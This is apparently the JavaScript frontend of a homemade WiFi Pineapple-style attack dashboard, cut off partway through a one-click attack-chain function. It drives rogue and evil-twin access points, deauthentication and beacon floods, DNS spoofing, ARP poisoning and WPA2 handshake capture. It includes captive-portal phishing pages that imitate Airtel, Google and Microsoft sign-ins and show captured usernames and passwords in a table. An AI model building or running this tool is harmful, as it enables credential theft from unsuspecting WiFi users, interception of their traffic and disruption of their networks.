// NokiaPine Dashboard — Frontend Logic
// Communicates with pineapple_api.py backend on port 8080

const API = '';  // Same host — relative URLs
const dnsRules = [];
let captureActive = false;
let apActive = false;
let cmdHistory = [];
let historyIdx = -1;

// ── Animated Background ──────────────────────────────────────
(function initBg() {
  const canvas = document.getElementById('bg-canvas');
  const ctx = canvas.getContext('2d');
  let W, H, particles = [];

  function resize() {
    W = canvas.width = window.innerWidth;
    H = canvas.height = window.innerHeight;
  }

  function spawnParticle() {
    return {
      x: Math.random() * W,
      y: Math.random() * H,
      vx: (Math.random() - 0.5) * 0.3,
      vy: (Math.random() - 0.5) * 0.3,
      r: Math.random() * 1.5 + 0.5,
      a: Math.random() * 0.5 + 0.1
    };
  }

  function init() {
    resize();
    particles = Array.from({ length: 80 }, spawnParticle);
  }

  function draw() {
    ctx.clearRect(0, 0, W, H);
    particles.forEach((p, i) => {
      p.x += p.vx; p.y += p.vy;
      if (p.x < 0) p.x = W; if (p.x > W) p.x = 0;
      if (p.y < 0) p.y = H; if (p.y > H) p.y = 0;

      ctx.beginPath();
      ctx.arc(p.x, p.y, p.r, 0, Math.PI * 2);
      ctx.fillStyle = `rgba(99,179,237,${p.a})`;
      ctx.fill();

      // Draw connections
      particles.slice(i + 1).forEach(p2 => {
        const dx = p.x - p2.x, dy = p.y - p2.y;
        const dist = Math.sqrt(dx * dx + dy * dy);
        if (dist < 130) {
          ctx.beginPath();
          ctx.moveTo(p.x, p.y); ctx.lineTo(p2.x, p2.y);
          ctx.strokeStyle = `rgba(99,179,237,${0.06 * (1 - dist / 130)})`;
          ctx.lineWidth = 0.5;
          ctx.stroke();
        }
      });
    });
    requestAnimationFrame(draw);
  }

  window.addEventListener('resize', resize);
  init(); draw();
})();

// ── Live Clock ───────────────────────────────────────────────
setInterval(() => {
  document.getElementById('live-time').textContent =
    new Date().toLocaleTimeString('en-GB');
}, 1000);

// ── Navigation ───────────────────────────────────────────────
document.querySelectorAll('.nav-item').forEach(item => {
  item.addEventListener('click', () => {
    const tab = item.dataset.tab;
    document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    item.classList.add('active');
    document.getElementById(`tab-${tab}`).classList.add('active');
    document.getElementById('page-title').textContent =
      item.textContent.trim().replace(/^[^\w]+/, '');

    if (tab === 'clients') loadClients();
    if (tab === 'dashboard') updateStats();

    // Close sidebar on mobile
    if (window.innerWidth <= 900)
      document.getElementById('sidebar').classList.remove('open');
  });
});

document.getElementById('menu-toggle').addEventListener('click', () => {
  document.getElementById('sidebar').classList.toggle('open');
});

// ── API Helpers ───────────────────────────────────────────────
async function api(endpoint, method = 'GET', body = null) {
  try {
    const opts = { method, headers: { 'Content-Type': 'application/json' } };
    if (body) opts.body = JSON.stringify(body);
    const res = await fetch(`/cgi-bin/${endpoint}.cgi`, opts);
    return await res.json();
  } catch (e) {
    console.error(`API Error (${endpoint}):`, e);
    return { error: e.message };
  }
}

// ── Status Updates ────────────────────────────────────────────
async function updateStats() {
  const data = await api('status');
  if (data.error) {
    setStatusOffline();
    return;
  }

  setStatusOnline();

  // CPU
  const cpu = parseFloat(data.cpu_percent || 0);
  document.getElementById('cpu-val').textContent = `${cpu.toFixed(1)}%`;
  document.getElementById('cpu-bar').style.width = `${cpu}%`;

  // RAM
  const ramPct = parseFloat(data.ram_percent || 0);
  document.getElementById('ram-val').textContent = `${ramPct.toFixed(0)}%`;
  document.getElementById('ram-bar').style.width = `${ramPct}%`;

  // Uptime
  document.getElementById('uptime-val').textContent = data.uptime || '—';

  // Clients
  document.getElementById('clients-val').textContent = data.clients || '0';
  document.getElementById('wifi-clients-badge').textContent = `${data.clients || 0} clients`;
}

function setStatusOnline() {
  const dot = document.getElementById('status-dot');
  dot.className = 'status-dot online';
  document.getElementById('status-text').textContent = 'Connected';
}

function setStatusOffline() {
  const dot = document.getElementById('status-dot');
  dot.className = 'status-dot offline';
  document.getElementById('status-text').textContent = 'Offline';
}

// ── Activity Log ──────────────────────────────────────────────
function addLog(msg, type = 'info') {
  const feed = document.getElementById('log-feed');
  const t = new Date().toLocaleTimeString('en-GB');
  const div = document.createElement('div');
  div.className = `log-entry ${type}`;
  div.textContent = `[${t}] ${msg}`;
  feed.prepend(div);
  if (feed.children.length > 100) feed.removeChild(feed.lastChild);
}

// ── WiFi / Rogue AP ───────────────────────────────────────────
async function startAP() {
  const ssid = document.getElementById('ap-ssid').value || 'Free_WiFi';
  const ch = document.getElementById('ap-channel').value;
  addLog(`Starting Rogue AP: "${ssid}" on ch${ch}...`, 'warn');
  const r = await api('ap_control', 'POST', { ssid, channel: ch });
  if (r.error) { addLog(`AP Error: ${r.error}`, 'error'); return; }
  apActive = true;
  document.getElementById('ap-status-val').textContent = ssid;
  document.getElementById('ap-pill').textContent = 'ACTIVE';
  document.getElementById('ap-pill').className = 'status-pill online';
  addLog(`Rogue AP "${ssid}" is now active.`, 'success');
}

async function stopAP() {
  await api('ap_control', 'POST');
  apActive = false;
  document.getElementById('ap-status-val').textContent = 'Inactive';
  document.getElementById('ap-pill').textContent = 'OFFLINE';
  document.getElementById('ap-pill').className = 'status-pill offline';
  addLog('Rogue AP stopped.', 'info');
}

async function startEvilTwin() {
  const ssid = document.getElementById('q-ssid').value;
  if (!ssid) { addLog('Enter an SSID to clone.', 'error'); return; }
  document.getElementById('ap-ssid').value = ssid;
  // Switch to WiFi tab
  document.querySelector('[data-tab=wifi]').click();
  addLog(`Cloning SSID: "${ssid}"...`, 'warn');
  await startAP();
}

async function scanNetworks() {
  addLog('Scanning for nearby networks...', 'info');
  const r = await api('wifi_scan');
  const list = document.getElementById('network-list');
  list.innerHTML = '';

  if (!r.networks || r.networks.length === 0) {
    list.innerHTML = '<div class="empty-state">No networks found</div>';
    return;
  }

  r.networks.forEach(net => {
    const bars = net.signal > -60 ? '▂▄▆█' : net.signal > -75 ? '▂▄▆_' : '▂▄__';
    const el = document.createElement('div');
    el.className = 'network-item';
    el.innerHTML = `
      <div>
        <div class="network-ssid">${net.ssid}</div>
        <div class="network-meta">CH${net.channel} · ${net.security} · ${net.bssid}</div>
      </div>
      <div style="text-align:right">
        <div class="signal-bar" title="${net.signal} dBm">${bars}</div>
        <div class="network-meta">${net.signal} dBm</div>
      </div>`;
    el.addEventListener('click', () => {
      document.getElementById('ap-ssid').value = net.ssid;
      document.getElementById('ap-channel').value = net.channel;
      document.getElementById('deauth-bssid').value = net.bssid;
      addLog(`Selected: ${net.ssid} (${net.bssid})`, 'info');
    });
    list.appendChild(el);
  });

  addLog(`Found ${r.networks.length} networks.`, 'success');
}

async function sendDeauth() {
  const mac   = document.getElementById('deauth-mac').value || 'FF:FF:FF:FF:FF:FF';
  const bssid = document.getElementById('deauth-bssid').value;
  if (!bssid) { addLog('Set a target BSSID first.', 'error'); return; }
  addLog(`Sending deauth to ${mac} from ${bssid}...`, 'warn');
  const r = await api('deauth', 'POST', { mac, bssid });
  addLog(r.error ? `Deauth error: ${r.error}` : 'Deauth frame sent.', r.error ? 'error' : 'success');
}

async function deauthAll() {
  addLog('Deauthing all connected clients...', 'warn');
  await api('deauth', 'POST', { mac: 'FF:FF:FF:FF:FF:FF', bssid: 'broadcast' });
  addLog('Broadcast deauth sent.', 'warn');
}

// ── Clients ───────────────────────────────────────────────────
async function loadClients() {
  const r = await api('clients');
  const tbody = document.getElementById('clients-tbody');
  tbody.innerHTML = '';

  if (!r.clients || r.clients.length === 0) {
    tbody.innerHTML = '<tr><td colspan="6" class="empty-state">No clients connected</td></tr>';
    document.getElementById('clients-count-badge').textContent = '0';
    return;
  }

  document.getElementById('clients-count-badge').textContent = r.clients.length;
  document.getElementById('clients-val').textContent = r.clients.length;

  r.clients.forEach(c => {
    const tr = document.createElement('tr');
    tr.innerHTML = `
      <td>${c.ip}</td>
      <td><code>${c.mac}</code></td>
      <td>${c.hostname || '—'}</td>
      <td>${c.iface || 'br0'}</td>
      <td>${c.since || '—'}</td>
      <td>
        <button class="btn btn-secondary btn-sm" onclick="kickClient('${c.mac}')">Kick</button>
        <button class="btn btn-danger btn-sm"    onclick="deauthClient('${c.mac}')">Deauth</button>
      </td>`;
    tbody.appendChild(tr);
  });
}

async function kickClient(mac) {
  await api('terminal_exec', 'POST', { cmd: 'kick' }, 'POST', { mac });
  addLog(`Kicked client: ${mac}`, 'warn');
  loadClients();
}

async function deauthClient(mac) {
  await api('deauth', 'POST', { mac, bssid: 'auto' });
  addLog(`Deauthed: ${mac}`, 'warn');
}

// ── DNS Spoof ─────────────────────────────────────────────────
async function addDNSRule() {
  const domain = document.getElementById('dns-domain').value;
  const ip     = document.getElementById('dns-ip').value || '192.168.1.1';
  if (!domain) { addLog('Enter a domain for the spoof rule.', 'error'); return; }
  await api('dns_control', 'POST', { domain, ip });
  dnsRules.push({ domain, ip });
  renderDNSRules();
  addLog(`DNS spoof added: ${domain} → ${ip}`, 'success');
}

function quickDNS() {
  const domain = document.getElementById('q-domain').value;
  if (!domain) { addLog('Enter a domain.', 'error'); return; }
  document.getElementById('dns-domain').value = domain;
  addDNSRule();
}

async function flushDNS() {
  await api('dns_control.cgi', 'POST', { action: 'flush' });
  dnsRules.length = 0;
  renderDNSRules();
  addLog('All DNS spoof rules flushed.', 'warn');
}

function renderDNSRules() {
  const list = document.getElementById('dns-rules-list');
  document.getElementById('dns-rules-count').textContent = dnsRules.length;
  if (dnsRules.length === 0) {
    list.innerHTML = '<div class="empty-state">No rules active</div>';
    return;
  }
  list.innerHTML = dnsRules.map((r, i) => `
    <div class="rule-item">
      <span><span class="rule-domain">${r.domain}</span><span class="rule-arrow">→</span><span class="rule-ip">${r.ip}</span></span>
      <button class="btn btn-danger btn-sm" onclick="removeRule(${i})">✕</button>
    </div>`).join('');
}

async function removeRule(i) {
  const r = dnsRules[i];
  await api('dns_control.cgi', 'POST', { action: 'remove', domain: r.domain });
  dnsRules.splice(i, 1);
  renderDNSRules();
  addLog(`DNS rule removed: ${r.domain}`, 'info');
}

async function addPreset(domain) {
  document.getElementById('dns-domain').value = domain;
  await addDNSRule();
}

// ── Captive Portal ────────────────────────────────────────────
async function deployCaptive() {
  const title = document.getElementById('cp-title').value;
  const org   = document.getElementById('cp-org').value;
  const style = document.getElementById('cp-style').value;
  addLog(`Deploying captive portal: "${title}"...`, 'warn');
  const r = await api('captive/start', 'POST', { title, org, style });
  if (r.error) { addLog(`Portal error: ${r.error}`, 'error'); return; }
  addLog('Captive portal deployed. Redirecting all HTTP traffic.', 'success');
}

async function stopCaptive() {
  await api('captive_control.cgi', 'POST', { action: 'stop' });
  addLog('Captive portal stopped.', 'info');
}

async function clearCreds() {
  await api('captive_creds', 'POST', 'POST');
  document.getElementById('creds-tbody').innerHTML =
    '<tr><td colspan="4" class="empty-state">No credentials captured yet</td></tr>';
  addLog('Credential store cleared.', 'info');
}

// Poll for credentials
async function pollCreds() {
  const r = await api('captive_creds');
  if (r.creds && r.creds.length > 0) {
    const tbody = document.getElementById('creds-tbody');
    tbody.innerHTML = '';
    r.creds.forEach(c => {
      const tr = document.createElement('tr');
      tr.innerHTML = `<td>${c.time}</td><td>${c.ip}</td><td><b>${c.username}</b></td><td>${c.password}</td>`;
      tbody.appendChild(tr);
    });
    document.getElementById('alert-count').textContent = `${r.creds.length} Creds`;
  }
}

// ── Packet Capture ────────────────────────────────────────────
async function startCapture() {
  const iface  = document.getElementById('cap-iface').value;
  const filter = document.getElementById('cap-filter').value;
  const count  = document.getElementById('cap-count').value;
  addLog(`Starting tcpdump on ${iface} (filter: "${filter}")...`, 'warn');
  const r = await api('capture_control', 'POST', { action: 'start', iface, filter, count });
  if (r.error) { addLog(`Capture error: ${r.error}`, 'error'); return; }
  captureActive = true;
  // ... rest of UI updates
  addLog(`Capture started on ${iface}.`, 'success');
}

async function stopCapture() {
  await api('capture_control.cgi', 'POST', { action: 'stop' });
  captureActive = false;
  document.getElementById('cap-status-val').textContent = 'Idle';
  document.getElementById('cap-pill').textContent = 'IDLE';
  document.getElementById('cap-pill').className = 'status-pill offline';
  document.getElementById('cap-live-badge').textContent = '● IDLE';
  addLog('Packet capture stopped.', 'info');
}

async function downloadPcap() {
  window.location = '/api/capture/download';
}

// Poll capture output
async function pollCapture() {
  if (!captureActive) return;
  const r = await api('capture_control');
  if (r.lines && r.lines.length > 0) {
    const feed = document.getElementById('cap-feed');
    r.lines.forEach(l => {
      const div = document.createElement('div');
      div.className = 'log-entry info';
      div.textContent = l;
      feed.prepend(div);
    });
    if (feed.children.length > 200) {
      while (feed.children.length > 200) feed.removeChild(feed.lastChild);
    }
  }
}

// ── Terminal ──────────────────────────────────────────────────
document.getElementById('term-input').addEventListener('keydown', e => {
  if (e.key === 'Enter') { runCommand(); }
  else if (e.key === 'ArrowUp') {
    if (historyIdx < cmdHistory.length - 1) {
      historyIdx++;
      e.target.value = cmdHistory[cmdHistory.length - 1 - historyIdx];
    }
  } else if (e.key === 'ArrowDown') {
    if (historyIdx > 0) {
      historyIdx--;
      e.target.value = cmdHistory[cmdHistory.length - 1 - historyIdx];
    } else {
      historyIdx = -1;
      e.target.value = '';
    }
  }
});

async function runCommand() {
  const inp = document.getElementById('term-input');
  const cmd = inp.value.trim();
  if (!cmd) return;
  inp.value = '';
  historyIdx = -1;
  cmdHistory.push(cmd);

  const out = document.getElementById('term-output');

  const cmdLine = document.createElement('div');
  cmdLine.className = 'term-line';
  cmdLine.innerHTML = `<span class="term-prompt">root@NokiaPine:~#</span> ${cmd}`;
  out.appendChild(cmdLine);

  const r = await api('terminal_exec', 'POST', { cmd });

  if (r.output) {
    r.output.split('\n').forEach(line => {
      const div = document.createElement('div');
      div.className = 'term-output-line';
      div.textContent = line;
      out.appendChild(div);
    });
  }
  if (r.error) {
    const div = document.createElement('div');
    div.className = 'term-error-line';
    div.textContent = r.error;
    out.appendChild(div);
  }

  out.scrollTop = out.scrollHeight;
}

// ── Packet Wireshark View ────────────────────────────────────
let allPackets = [];
let packetCount = 0;
let statsCounters = { tcp: 0, udp: 0, dns: 0, http: 0 };

// Traffic chart data
const chartData = Array(60).fill(0);
let chartCtx = null;
let lastPacketCount = 0;

function initChart() {
  const canvas = document.getElementById('traffic-chart');
  if (!canvas) return;
  chartCtx = canvas.getContext('2d');
  canvas.width = canvas.offsetWidth * window.devicePixelRatio;
  canvas.height = canvas.offsetHeight * window.devicePixelRatio;
  chartCtx.scale(window.devicePixelRatio, window.devicePixelRatio);
  drawChart();
}

function drawChart() {
  if (!chartCtx) return;
  const canvas = document.getElementById('traffic-chart');
  const W = canvas.offsetWidth, H = canvas.offsetHeight;
  chartCtx.clearRect(0, 0, W, H);
  const max = Math.max(...chartData, 1);
  const step = W / chartData.length;

  // Grid lines
  chartCtx.strokeStyle = 'rgba(255,255,255,0.04)';
  chartCtx.lineWidth = 1;
  for (let i = 0; i < 4; i++) {
    const y = H - (i + 1) * (H / 4);
    chartCtx.beginPath(); chartCtx.moveTo(0, y); chartCtx.lineTo(W, y); chartCtx.stroke();
  }

  // Gradient fill
  const grad = chartCtx.createLinearGradient(0, 0, 0, H);
  grad.addColorStop(0, 'rgba(99,179,237,0.4)');
  grad.addColorStop(1, 'rgba(99,179,237,0.0)');

  chartCtx.beginPath();
  chartCtx.moveTo(0, H);
  chartData.forEach((v, i) => {
    chartCtx.lineTo(i * step, H - (v / max) * (H - 8));
  });
  chartCtx.lineTo(W, H);
  chartCtx.closePath();
  chartCtx.fillStyle = grad;
  chartCtx.fill();

  // Line
  chartCtx.beginPath();
  chartCtx.strokeStyle = '#63b3ed';
  chartCtx.lineWidth = 1.5;
  chartData.forEach((v, i) => {
    const x = i * step, y = H - (v / max) * (H - 8);
    i === 0 ? chartCtx.moveTo(x, y) : chartCtx.lineTo(x, y);
  });
  chartCtx.stroke();
}

function parsePacketLine(line) {
  // Parse tcpdump line: "12:34:56.789 IP src > dst: proto"
  const proto = line.includes(' TCP') || line.includes('.http') ? 'TCP'
    : line.includes(' UDP') || line.includes('DNS') ? 'UDP'
    : line.includes('ARP') ? 'ARP'
    : line.includes('ICMP') ? 'ICMP' : 'Other';

  const isDns = line.includes('DNS') || line.includes('.domain');
  const isHttp = line.includes('.http') || line.includes('.https') || line.includes(' 80') || line.includes(' 443');
  const finalProto = isDns ? 'DNS' : isHttp ? 'HTTP' : proto;

  // Extract IPs
  const ipMatch = line.match(/(\d+\.\d+\.\d+\.\d+)[.\d]*\s*>\s*(\d+\.\d+\.\d+\.\d+)/);
  const src = ipMatch ? ipMatch[1] : '—';
  const dst = ipMatch ? ipMatch[2] : '—';
  const lenMatch = line.match(/length (\d+)/);
  const len = lenMatch ? lenMatch[1] : '—';

  const timeMatch = line.match(/^(\S+)/);
  const time = timeMatch ? timeMatch[1] : '—';

  return { time, src, dst, proto: finalProto, len, info: line.slice(0, 80) };
}

function addPacketRow(line) {
  const pkt = parsePacketLine(line);
  packetCount++;
  allPackets.push({ ...pkt, raw: line, num: packetCount });

  // Update counters
  if (pkt.proto === 'TCP' || pkt.proto === 'HTTP') statsCounters.tcp++;
  if (pkt.proto === 'UDP' || pkt.proto === 'DNS')  statsCounters.udp++;
  if (pkt.proto === 'DNS')  statsCounters.dns++;
  if (pkt.proto === 'HTTP') statsCounters.http++;

  document.getElementById('ts-total').textContent = packetCount;
  document.getElementById('ts-tcp').textContent = statsCounters.tcp;
  document.getElementById('ts-udp').textContent = statsCounters.udp;
  document.getElementById('ts-dns').textContent = statsCounters.dns;
  document.getElementById('ts-http').textContent = statsCounters.http;

  const filter = document.getElementById('pkt-search')?.value?.toLowerCase() || '';
  if (!filter || line.toLowerCase().includes(filter)) {
    const cls = { TCP:'pkt-tcp', UDP:'pkt-udp', DNS:'pkt-dns', HTTP:'pkt-http', ARP:'pkt-arp', ICMP:'pkt-icmp' }[pkt.proto] || 'pkt-other';
    const tbody = document.getElementById('packet-tbody');
    if (packetCount === 1) tbody.innerHTML = '';
    const tr = document.createElement('tr');
    tr.className = cls;
    tr.dataset.raw = line;
    tr.innerHTML = `<td>${packetCount}</td><td style="font-family:var(--font-mono);font-size:11px">${pkt.time}</td>
      <td style="color:#63b3ed">${pkt.src}</td><td style="color:#76e4a7">${pkt.dst}</td>
      <td><span style="padding:2px 8px;border-radius:20px;font-size:11px;font-weight:600;background:rgba(99,179,237,0.1);color:var(--accent)">${pkt.proto}</span></td>
      <td>${pkt.len}</td><td style="color:var(--text-muted);font-size:11px">${pkt.info}</td>`;
    tbody.insertBefore(tr, tbody.firstChild);
    if (tbody.children.length > 200) tbody.removeChild(tbody.lastChild);
  }
}

function filterPackets() {
  const filter = document.getElementById('pkt-search').value.toLowerCase();
  document.querySelectorAll('#packet-tbody tr').forEach(tr => {
    tr.style.display = (!filter || (tr.dataset.raw || tr.textContent).toLowerCase().includes(filter)) ? '' : 'none';
  });
}

function clearPackets() {
  allPackets = []; packetCount = 0;
  statsCounters = { tcp: 0, udp: 0, dns: 0, http: 0 };
  ['ts-total','ts-tcp','ts-udp','ts-dns','ts-http'].forEach(id => document.getElementById(id).textContent = '0');
  document.getElementById('packet-tbody').innerHTML = '<tr><td colspan="7" class="empty-state">Cleared</td></tr>';
}

function setFilter(f) { document.getElementById('cap-filter').value = f; }

// Override pollCapture to also add to Wireshark view
const origPollCapture = pollCapture;
async function pollCapture() {
  if (!captureActive) return;
  const r = await api('capture_control');
  if (r.lines && r.lines.length > 0) {
    const pps = r.lines.length;
    document.getElementById('ts-pps').textContent = pps;
    chartData.push(pps); chartData.shift();
    drawChart();
    r.lines.forEach(l => addPacketRow(l));
  }
}

// ── Custom Captive Portal HTML ───────────────────────────────
async function saveCustomHtml() {
  const html = document.getElementById('custom-html-editor').value;
  const r = await api('captive/custom_html', 'POST', { html });
  document.getElementById('html-status').textContent = r.error
    ? `Error: ${r.error}`
    : '✅ Custom HTML saved and set as active portal';
  document.getElementById('cp-style').value = 'custom';
}

function previewPortal() {
  const html = document.getElementById('custom-html-editor').value;
  const modal = document.getElementById('preview-modal');
  const iframe = document.getElementById('preview-iframe');
  modal.classList.add('open');
  iframe.srcdoc = html;
}

function closePreview() {
  document.getElementById('preview-modal').classList.remove('open');
}

const PORTAL_TEMPLATES = {
  generic: null, // uses defaults
  airtel: `<!DOCTYPE html><html><head><title>Airtel WiFi</title><style>
    *{box-sizing:border-box;margin:0;padding:0}body{background:#e8192c;font-family:sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh}
    .card{background:#fff;border-radius:12px;padding:40px;width:380px;text-align:center}.logo{color:#e8192c;font-size:28px;font-weight:800;margin-bottom:16px}
    input{width:100%;padding:12px;border:1px solid #ddd;border-radius:8px;margin-bottom:12px;font-size:14px;outline:none}
    button{width:100%;padding:12px;background:#e8192c;color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer}
  </style></head><body><div class="card"><div class="logo">Airtel</div><h2 style="margin-bottom:8px">Airtel Wi-Fi</h2>
  <p style="color:#666;font-size:14px;margin-bottom:20px">Login to access internet</p>
  <form method="POST" action="/portal/submit"><input name="username" placeholder="Mobile Number" /><input name="password" type="password" placeholder="Password" /><button>Connect</button></form></div></body></html>`,
  google: `<!DOCTYPE html><html><head><title>Google Sign in</title><style>
    *{box-sizing:border-box;margin:0;padding:0}body{font-family:'Roboto',sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;background:#fff}
    .card{width:360px;border:1px solid #ddd;border-radius:8px;padding:48px 40px}
    .glogo{display:flex;gap:2px;font-size:28px;font-weight:400;margin-bottom:24px;justify-content:center}
    .g-b{color:#4285f4}.g-o{color:#ea4335}.g-o2{color:#fbbc05}.g-g{color:#34a853}
    h2{font-size:24px;font-weight:400;margin-bottom:8px}p{color:#5f6368;font-size:14px;margin-bottom:24px}
    input{width:100%;padding:14px 16px;border:1px solid #ddd;border-radius:4px;font-size:15px;margin-bottom:12px;outline:none}
    button{float:right;padding:10px 24px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-weight:600;cursor:pointer}
  </style></head><body><div class="card">
  <div class="glogo"><span class="g-b">G</span><span class="g-o">o</span><span class="g-o2">o</span><span class="g-b">g</span><span class="g-g">l</span><span class="g-o">e</span></div>
  <h2>Sign in</h2><p>Use your Google Account</p>
  <form method="POST" action="/portal/submit"><input name="username" type="email" placeholder="Email or phone" /><input name="password" type="password" placeholder="Enter your password" /><button>Next</button></form>
  </div></body></html>`,
  microsoft: `<!DOCTYPE html><html><head><title>Microsoft Sign in</title><style>
    *{box-sizing:border-box;margin:0;padding:0}body{font-family:'Segoe UI',sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;background:#f3f2f1}
    .card{background:#fff;width:440px;padding:44px;box-shadow:0 2px 6px rgba(0,0,0,0.2)}
    .mslogo{font-size:24px;font-weight:600;color:#252525;margin-bottom:24px;display:flex;align-items:center;gap:10px}
    .ms-grid{display:grid;grid-template-columns:1fr 1fr;gap:2px;width:24px;height:24px}
    .ms-grid span{background:#f25022;display:block} .ms-grid span:nth-child(2){background:#7fba00} .ms-grid span:nth-child(3){background:#00a4ef} .ms-grid span:nth-child(4){background:#ffb900}
    h2{font-size:24px;font-weight:600;margin-bottom:16px}
    input{width:100%;padding:8px 0;border:none;border-bottom:1px solid #605e5c;font-size:15px;margin-bottom:24px;outline:none;background:transparent}
    button{padding:8px 24px;background:#0067b8;color:#fff;border:none;font-size:14px;font-weight:600;cursor:pointer}
  </style></head><body><div class="card">
  <div class="mslogo"><div class="ms-grid"><span></span><span></span><span></span><span></span></div>Microsoft</div>
  <h2>Sign in</h2>
  <form method="POST" action="/portal/submit"><input name="username" placeholder="Email, phone, or Skype" /><input name="password" type="password" placeholder="Password" /><button>Sign in</button></form>
  </div></body></html>`
};

function loadPortalTemplate() {
  const style = document.getElementById('cp-style').value;
  if (style !== 'custom' && PORTAL_TEMPLATES[style]) {
    document.getElementById('custom-html-editor').value = PORTAL_TEMPLATES[style];
    document.getElementById('html-status').textContent = `Template loaded: ${style} — Click "Save & Use" to deploy`;
  }
}

// Override deployCaptive to use custom HTML if set
const _origDeployCaptive = deployCaptive;
async function deployCaptive() {
  const style = document.getElementById('cp-style').value;
  if (style === 'custom') {
    await saveCustomHtml();
  }
  await _origDeployCaptive();
}

// Init chart when capture tab opens
document.querySelector('[data-tab=capture]').addEventListener('click', () => {
  setTimeout(initChart, 100);
});

// Tab keyboard shortcuts
document.addEventListener('keydown', e => {
  if (e.target.tagName === 'INPUT' || e.target.tagName === 'TEXTAREA') return;
  const tabs = ['dashboard','wifi','clients','dns','captive','capture','terminal','settings','about'];
  const map = {'1':'dashboard','2':'wifi','3':'clients','4':'dns','5':'captive','6':'capture','7':'terminal','8':'settings','9':'about'};
  if (map[e.key]) document.querySelector(`[data-tab=${map[e.key]}]`)?.click();
});

// ── Settings ──────────────────────────────────────────────────
async function changePassword() {
  const pw = document.getElementById('new-pw').value;
  if (!pw) { addLog('Enter a new password.', 'error'); return; }
  await api('settings/password', 'POST', { password: pw });
  addLog('Password updated.', 'success');
}

async function saveSettings() {
  addLog('Settings saved.', 'success');
}

async function rebootRouter() {
  if (!confirm('Are you sure you want to reboot the router?')) return;
  addLog('Rebooting router...', 'warn');
  await api('system_reboot', 'POST');
}

// ── Settings — Web Control Functions ─────────────────────────
async function setDNS() {
  const dns = document.getElementById('custom-dns').value;
  if (!dns) return;
  const r = await api('terminal_exec', 'POST', { cmd: `uci set network.wan.dns=${dns} && uci commit network && /etc/init.d/network reload 2>/dev/null; echo "ok"` });
  addLog(`Custom DNS set: ${dns}`, 'success');
  showCmdOutput(`DNS → ${dns}\n${r.output}`);
}

async function blockPort() {
  const port = document.getElementById('fw-port').value;
  if (!port) return;
  const r = await api('terminal_exec', 'POST', { cmd: `iptables -I OUTPUT -p tcp --dport ${port} -j DROP && iptables -I INPUT -p tcp --dport ${port} -j DROP && echo "blocked"` });
  addLog(`Port ${port} blocked via iptables`, 'warn');
  showCmdOutput(r.output);
}

async function quickCmd() {
  const cmd = document.getElementById('quick-cmd').value;
  if (!cmd) return;
  const r = await api('terminal_exec', 'POST', { cmd });
  showCmdOutput(r.output || r.error);
}

function showCmdOutput(text) {
  const el = document.getElementById('cmd-output');
  if (!el) return;
  const d = document.createElement('div');
  d.className = 'log-entry info';
  d.textContent = text;
  el.prepend(d);
}

// ── Band selector (2.4 / 5 GHz) ─────────────────────────────
function setBand(band) {
  const btn24 = document.getElementById('band-24');
  const btn50  = document.getElementById('band-50');
  const g24    = document.getElementById('ch-24g');
  const g5     = document.getElementById('ch-5g');
  if (band === '2.4') {
    btn24.classList.add('active'); btn50.classList.remove('active');
    g24.style.display = ''; g5.style.display = 'none';
    document.getElementById('ap-channel').value = '6';
    addLog('Band switched to 2.4 GHz (ra0)', 'info');
  } else {
    btn50.classList.add('active'); btn24.classList.remove('active');
    g5.style.display = ''; g24.style.display = 'none';
    document.getElementById('ap-channel').value = '36';
    addLog('Band switched to 5 GHz (rai0) — requires dual-band support', 'warn');
  }
}

// ── Advanced Attack Launchers ─────────────────────────────────
async function launchBeaconFlood() {
  const count = document.getElementById('flood-count')?.value || 20;
  addLog(`Launching SSID Beacon Flood (${count} fake networks)...`, 'warn');
  const r = await api('terminal_exec', 'POST', { cmd: `/flash/pineapple/beacon_flood.sh ${count} ra0 &` });
  addLog('Beacon flood started. Use terminal to monitor.', 'success');
}

async function launchArpPoison() {
  const target = document.getElementById('arp-target').value;
  const gateway = document.getElementById('arp-gw').value || '192.168.1.1';
  if (!target) { addLog('Enter target IP for ARP poison.', 'error'); return; }
  addLog(`ARP poisoning: ${target} ↔ ${gateway}`, 'warn');
  await api('terminal_exec', 'POST', { cmd: `/flash/pineapple/arp_poison.sh ${target} ${gateway} br0 &` });
  addLog('ARP poison active. Traffic is flowing through this device.', 'success');
}

async function stopArpPoison() {
  await api('terminal_exec', 'POST', { cmd: 'killall -9 python3 arp_poison.sh 2>/dev/null' });
  addLog('ARP poison stopped.', 'info');
}

async function launchNetScan() {
  const subnet = document.getElementById('scan-subnet')?.value || '192.168.1';
  addLog(`Scanning ${subnet}.0/24...`, 'info');
  const r = await api('terminal_exec', 'POST', { cmd: `/flash/pineapple/net_scan.sh ${subnet}`, timeout: 20 });
  const out = document.getElementById('scan-output');
  if (out) out.innerHTML = (r.output || '').split('\n')
    .map(l => `<div class="log-entry ${l.includes('[+]') ? 'success' : 'info'}">${l}</div>`).join('');
  addLog('Network scan complete.', 'success');
}

async function captureHandshake() {
  const bssid = document.getElementById('hs-bssid').value;
  const ch = document.getElementById('hs-ch').value || '6';
  if (!bssid) { addLog('Enter BSSID to capture handshake.', 'error'); return; }
  addLog(`Capturing WPA2 handshake for ${bssid} on ch${ch}...`, 'warn');
  const r = await api('terminal_exec', 'POST', {
    cmd: `tcpdump -i ra0 -w /tmp/handshake.pcap 'ether host ${bssid} and (subtype assoc-req or subtype reassoc-req or subtype auth)' -c 200 &`
  });
  addLog('Handshake capture started → /tmp/handshake.pcap', 'success');
}

async function downloadHandshake() {
  window.location = '/api/handshake/download';
}

// ── One-Click Full Attack Chain ──────────────────────────────
async function fullAttackChain() {
  const log = document.getElementById('attack-log');
  const addAtkLog = (m, type='info') => {
    const div = document.createElement('div');
    div.className = `log-entry ${type}`;
    div.textContent = `[CHAIN] ${m}`;
    log.prepend(div);
  };

  addAtkLog('Starting Automated Attack Chain...', 'warn');
  
  // 1. Scan for Targets
  addAtkLog('Step 1: Discovering hosts...');
  const net = await api('terminal_exec', 'POST', { cmd: '/flash/pineapple/net_scan.sh' });
  const hosts = (net.output || '').match(/\d+\.\d+\.\d+\.\d+/g) || [];
  if (hosts.length === 0) { addAtkLog('No hosts found. Aborting.', 'error'); return; }
  const target = hosts[0]; // Take first host
